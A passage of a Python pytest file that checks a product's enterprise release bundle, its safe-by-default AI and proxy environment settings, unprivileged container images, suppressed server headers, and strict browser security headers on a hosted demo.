    script = _read("deploy/enterprise/package_release.sh")
    shipped = set(re.findall(r'^cp (\S+) "\$\{OUT_DIR\}/"$', script, flags=re.M))
    for rel in shipped:
        assert (REPO / rel).is_file(), f"{rel} is copied by the release script but does not exist"
    assert "deploy/customer-bundle/nginx.sso-auth-request.conf.example" in shipped
    assert "docs/ENTERPRISE_LICENSING_AND_DEPLOYMENT.md" in shipped

    shipped_names = {Path(rel).name for rel in shipped}
    shipped_text = "".join(_read(rel) for rel in shipped if not rel.endswith(".conf.example"))
    # Any bundle file the shipped text names must be in the bundle.
    for name in set(re.findall(r"\b(nginx\.[A-Za-z0-9.-]+\.example|docker-compose\.[a-z]+\.yml|install\.sh)\b", shipped_text)):
        assert name in shipped_names, f"shipped docs mention {name}, which is not shipped"
    # The shipped doc does not send the customer to a file that stays in the repo.
    assert "deploy/README.md" not in _read("docs/ENTERPRISE_LICENSING_AND_DEPLOYMENT.md")
    assert "4-file" not in _read("docs/ENTERPRISE_LICENSING_AND_DEPLOYMENT.md") and "4-file" not in _read("README.md")


@pytest.mark.parametrize(
    "rel", ["deploy/customer-bundle/docker-compose.onprem.yml", "deploy/customer-bundle/docker-compose.cloud.yml"]
)
def test_customer_compose_passes_the_ai_controls_to_the_api(rel: str):
    text = _read(rel)
    for name in _AI_VARS:
        assert re.search(rf"(?m)^\s+{name}: \$\{{{name}:-[^}}]*\}}\s*$", text), f"{rel} does not pass {name}"
    # Off, empty or zero unless the customer sets them.
    assert "KRAKEN_AI_DISABLED: ${KRAKEN_AI_DISABLED:-0}" in text
    assert "KRAKEN_ALLOW_INSECURE_OUTBOUND: ${KRAKEN_ALLOW_INSECURE_OUTBOUND:-0}" in text
    assert "KRAKEN_AI_HOSTS_RESOLVED_BY_PROXY: ${KRAKEN_AI_HOSTS_RESOLVED_BY_PROXY:-0}" in text
    assert "KRAKEN_DEV_NO_AUTH" not in text


def test_the_ai_controls_are_documented_where_an_operator_looks():
    for rel in ("deploy/customer-bundle/.env.example", "docs/ENTERPRISE_LICENSING_AND_DEPLOYMENT.md", "README.md"):
        text = _read(rel)
        for name in _AI_VARS:
            assert name in text, f"{rel} does not mention {name}"
    env_example = _read("deploy/customer-bundle/.env.example")
    assert re.search(r"(?m)^KRAKEN_AI_DISABLED=0$", env_example)
    assert re.search(r"(?m)^KRAKEN_ALLOW_INSECURE_OUTBOUND=0$", env_example)
    assert re.search(r"(?m)^KRAKEN_AI_HOSTS_RESOLVED_BY_PROXY=0$", env_example)


def test_docs_say_what_the_code_does_about_the_proxy_secret():
    for rel in ("docs/ENTERPRISE_LICENSING_AND_DEPLOYMENT.md", "README.md", "docs/API_GUIDE.md"):
        text = _read(rel)
        assert "and/or `KRAKEN_TRUSTED_PROXY_CIDRS`" not in text, rel
        assert "and/or socket-peer CIDR" not in text, rel


def test_the_source_web_image_runs_unprivileged_like_the_customer_one():
    dockerfile = _read("frontend/Dockerfile")
    runtime = dockerfile[dockerfile.index(" AS runtime") - 60 :]
    assert "nginxinc/nginx-unprivileged" in runtime
    assert "USER 101:101" in runtime and "EXPOSE 8080" in runtime
    assert re.search(r"(?m)^\s*listen 8080;", _read("frontend/nginx.conf"))
    assert '- "127.0.0.1:8080:8080"' in _read("docker-compose.yml")


def test_api_images_do_not_announce_the_server_software():
    for rel in ("Dockerfile", "Dockerfile.appliance"):
        commands = [line for line in _read(rel).splitlines() if line.startswith("CMD") and "uvicorn" in line]
        assert commands, rel
        for line in commands:
            assert line.count("--no-server-header") == line.count("exec uvicorn"), rel


def test_the_hosted_demo_ui_sends_the_same_browser_protections_as_nginx():
    config = json.loads(_read("vercel.json"))
    (block,) = config["headers"]
    assert block["source"] == "/(.*)"
    sent = {item["key"]: item["value"] for item in block["headers"]}
    assert sent["X-Content-Type-Options"] == "nosniff"
    assert sent["X-Frame-Options"] == "DENY"
    assert "max-age=" in sent["Strict-Transport-Security"]
    csp = {part.split()[0]: part.split()[1:] for part in sent["Content-Security-Policy"].split(";") if part.strip()}
    assert csp["script-src"] == ["'self'"]
    assert csp["default-src"] == ["'self'"]
    assert csp["frame-ancestors"] == ["'none'"]
    assert csp["object-src"] == ["'none'"]
    # The page still reaches its API and the map hosts.
    assert "'self'" in csp["connect-src"] and "https://api.mapbox.com" in csp["connect-src"]
    assert "https://*.onrender.com" in csp["connect-src"]
    assert config["rewrites"], "the single-page rewrite must stay"
